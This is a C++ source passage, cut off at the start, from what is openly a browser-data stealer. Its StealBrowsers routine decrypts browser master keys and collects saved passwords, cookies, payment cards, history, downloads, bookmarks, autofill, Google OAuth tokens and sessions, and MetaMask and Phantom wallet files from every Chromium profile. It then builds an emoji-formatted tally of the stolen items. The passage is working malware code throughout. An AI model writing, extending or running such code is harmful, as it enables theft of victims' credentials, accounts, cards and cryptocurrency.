                      + (hsid ? "1" : "0") + " SSID=" + (ssid ? "1" : "0")
                      + " SAPISID=" + (sapisid ? "1" : "0") + " APISID="
                      + (apisid ? "1" : "0");
}

struct HistRow {
    std::string url;
    std::string title;
    long long visits;
    long long ts;
};

static void ExtractHistory(const std::string& profile, const std::vector<DWORD>& pids,
                           std::string& out, long& n) {
    std::string db = profile + "\\History";
    if (!HasFile(db)) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("urls", {"url", "title", "visit_count", "last_visit_time"}, rows)) return;
    std::vector<HistRow> v;
    for (auto& r : rows) {
        std::string u = Clean(CellText(r[0]));
        if (u.empty()) continue;
        long long lv = CellInt(r[3]);
        long long ts = lv ? (lv / 1000000LL - kChromeEpoch) : 0;
        if (ts < 0) ts = 0;
        v.push_back({u, Clean(CellText(r[1])), CellInt(r[2]), ts});
    }
    std::sort(v.begin(), v.end(), [](const HistRow& a, const HistRow& b) {
        return a.ts > b.ts;
    });
    for (size_t i = 0; i < v.size() && i < 2000; i++) {
        out += "[" + FmtTs(v[i].ts) + "] [x" + std::to_string(v[i].visits) + "] " + v[i].url;
        if (!v[i].title.empty()) out += " :: " + v[i].title;
        out += "\n";
        n++;
    }
}

static void ExtractDownloads(const std::string& profile, const std::vector<DWORD>& pids,
                             std::string& out, long& n) {
    std::string db = profile + "\\History";
    if (!HasFile(db)) return;
    MiniDb d;
    if (!OpenDb(db, pids, d)) return;
    std::vector<std::vector<Cell>> rows;
    if (!d.select("downloads", {"target_path", "tab_url", "total_bytes", "start_time",
                                "mime_type"},
                  rows))
        return;
    struct DlRow {
        std::string path;
        std::string url;
        long long size;
        long long ts;
        std::string mime;
    };
    std::vector<DlRow> v;
    for (auto& r : rows) {
        long long st = CellInt(r[3]);
        long long ts = st ? (st / 1000000LL - kChromeEpoch) : 0;
        if (ts < 0) ts = 0;
        v.push_back({Clean(CellText(r[0])), Clean(CellText(r[1])), CellInt(r[2]), ts,
                     Clean(CellText(r[4]))});
    }
    std::sort(v.begin(), v.end(), [](const DlRow& a, const DlRow& b) { return a.ts > b.ts; });
    for (size_t i = 0; i < v.size() && i < 500; i++) {
        out += "[" + FmtTs(v[i].ts) + "] " + v[i].path + " <= " + v[i].url + " ("
             + std::to_string(v[i].size) + " bytes) [" + v[i].mime + "]\n";
        n++;
    }
}

static void WalkBookmarks(const J& node, const std::string& folder, std::string& out, long& n) {
    if (node.t == 6) {
        const J* tp = JGet(node, "type");
        const J* nm = JGet(node, "name");
        std::string name = (nm && nm->t == 4) ? nm->s : folder;
        if (tp && tp->t == 4 && tp->s == "url") {
            const J* u = JGet(node, "url");
            if (u && u->t == 4 && !u->s.empty()) {
                out += "[" + folder + "] " + Clean(name) + " -> " + Clean(u->s) + "\n";
                n++;
            }
        }
        const J* ch = JGet(node, "children");
        if (ch && ch->t == 5) {
            for (auto& c : ch->a) WalkBookmarks(c, name, out, n);
        }
        for (auto& kv : node.o) {
            if (kv.first == "children" || kv.first == "meta_info" || kv.first == "sync_metadata")
                continue;
            if (kv.second.t == 6 && kv.first != "type" && kv.first != "name"
                && kv.first != "url")
                WalkBookmarks(kv.second, kv.first, out, n);
        }
    }
}

static void ExtractBookmarks(const std::string& profile, std::string& out, long& n) {
    std::string f = profile + "\\Bookmarks";
    if (!HasFile(f)) return;
    std::ifstream in(f, std::ios::binary);
    if (!in) return;
    std::string body((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    J root;
    if (!JParse(body, root)) return;
    const J* roots = JGet(root, "roots");
    if (roots) WalkBookmarks(*roots, "", out, n);
}

static const char* kWalletExts[][2] = {
    {"metamask", "nkbihfbeogaeaoehlefnkodbefgpgknn"},
    {"phantom", "bfnaelmomeimhlpmgdpogclmkbllkmhke"},
};

static void ExtractWallets(const std::string& profile, const std::string& bname,
                           std::vector<BrowserFile>& wfiles) {
    if (wfiles.size() >= 8) return;
    for (auto& w : kWalletExts) {
        std::string dir = profile + "\\Local Extension Settings\\" + w[1];
        std::error_code ec;
        fs::directory_iterator it(dir, ec);
        if (ec) continue;
        for (auto& e : it) {
            if (wfiles.size() >= 8) return;
            std::error_code ec2;
            if (!e.is_regular_file(ec2) || ec2) continue;
            std::string ext = Lower(e.path().extension().string());
            if (ext != ".ldb" && ext != ".log") continue;
            std::error_code ec3;
            auto sz = fs::file_size(e.path(), ec3);
            if (ec3 || sz == 0 || sz > 3 * 1024 * 1024) continue;
            std::ifstream f(e.path(), std::ios::binary);
            if (!f) continue;
            std::string data((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
            if (data.empty()) continue;
            BrowserFile bf;
            bf.name = std::string("wallet_") + bname + "_" + w[0] + "_"
                    + e.path().filename().string();
            bf.data = std::move(data);
            wfiles.push_back(std::move(bf));
        }
    }
}

BrowserOut StealBrowsers() {
    BrowserOut o;
    std::vector<std::pair<std::string, std::string>> browsers = Discover();
    for (auto& kv : browsers) {
        const std::string& bname = kv.first;
        const std::string& base = kv.second;
        Keys k;
        k.has10 = DpapiMasterKey(base, k.v10);
        std::vector<uint8_t> ab = StealAppBoundKey(base, bname);
        if (ab.size() == 32) {
            k.v20 = ab;
            k.has20 = true;
        }
        if (!k.has10 && !k.has20) continue;
        BrowserData it;
        it.name = bname;
        std::vector<DWORD> pids;
        TokenPids(DirToken(base), pids);
        bool touched = false;
        std::vector<BrowserFile> wfiles;
        for (auto& prof : Profiles(base)) {
            long n0 = 0;
            ExtractPasswords(prof, k, bname, pids, it.passwords, n0);
            it.npw += n0;
            n0 = 0;
            long ns0 = 0;
            ExtractCookies(prof, k, pids, it.cookies, n0, ns0);
            it.nck += n0;
            it.nskip += ns0;
            n0 = 0;
            ExtractCards(prof, k, pids, it.cards, n0);
            it.ncard += n0;
            n0 = 0;
            ExtractHistory(prof, pids, it.history, n0);
            it.nhist += n0;
            n0 = 0;
            ExtractDownloads(prof, pids, it.downloads, n0);
            it.ndl += n0;
            n0 = 0;
            ExtractBookmarks(prof, it.bookmarks, n0);
            it.nbm += n0;
            n0 = 0;
            ExtractAutofill(prof, pids, it.autofill, n0);
            it.nauto += n0;
            n0 = 0;
            ExtractGoogleTokens(prof, k, bname, pids, it.google_oauth, n0);
            it.ngoogle += n0;
            n0 = 0;
            ExtractGoogleSessions(prof, bname, pids, it.google_accounts, n0);
            it.ngoogle_acc += n0;
            ExtractWallets(prof, bname, wfiles);
            touched = true;
        }
        if (touched) {
            it.wallets = std::move(wfiles);
            BuildGoogleCookies(it);
            o.npw += it.npw;
            o.nck += it.nck;
            o.ncard += it.ncard;
            o.nskip += it.nskip;
            o.nhist += it.nhist;
            o.ndl += it.ndl;
            o.nbm += it.nbm;
            o.nauto += it.nauto;
            o.ngoogle += it.ngoogle;
            o.ngoogle_acc += it.ngoogle_acc;
            o.ngoogle_ck += it.ngoogle_ck;
            o.items.push_back(std::move(it));
        }
    }
    if (o.items.empty()) {
        o.summary = "\xF0\x9F\x8C\x90" "Browsers" "\xF0\x9F\x8C\x90" "\n"
                    "  \xE2\x80\xA2" " No browser data found";
        return o;
    }
    o.nbrowsers = (int)o.items.size();
    std::string r = "\xF0\x9F\x8C\x90" "Browsers" "\xF0\x9F\x8C\x90" "\n";
    for (auto& s : o.items) {
        r += "  \xE2\x80\xA2" " " + s.name + ": " + std::to_string(s.npw) + " passwords, "
           + std::to_string(s.nck) + " cookies, " + std::to_string(s.ncard) + " cards, "
           + std::to_string(s.ngoogle) + " oauth, " + std::to_string(s.ngoogle_acc)
           + " gacc, " + std::to_string(s.ngoogle_ck) + " gck [" + s.google_ckflags + "]\n";
    }
    r += "  \xE2\x80\xA2" " Totals: " + std::to_string(o.nbrowsers) + " browsers, "
       + std::to_string(o.npw) + " passwords, " + std::to_string(o.nck) + " cookies, "
       + std::to_string(o.ncard) + " cards, " + std::to_string(o.nhist) + " history, "
       + std::to_string(o.ngoogle) + " oauth, " + std::to_string(o.ngoogle_acc)
       + " gacc, " + std::to_string(o.ngoogle_ck) + " gck";
    o.summary = r;
    return o;
}
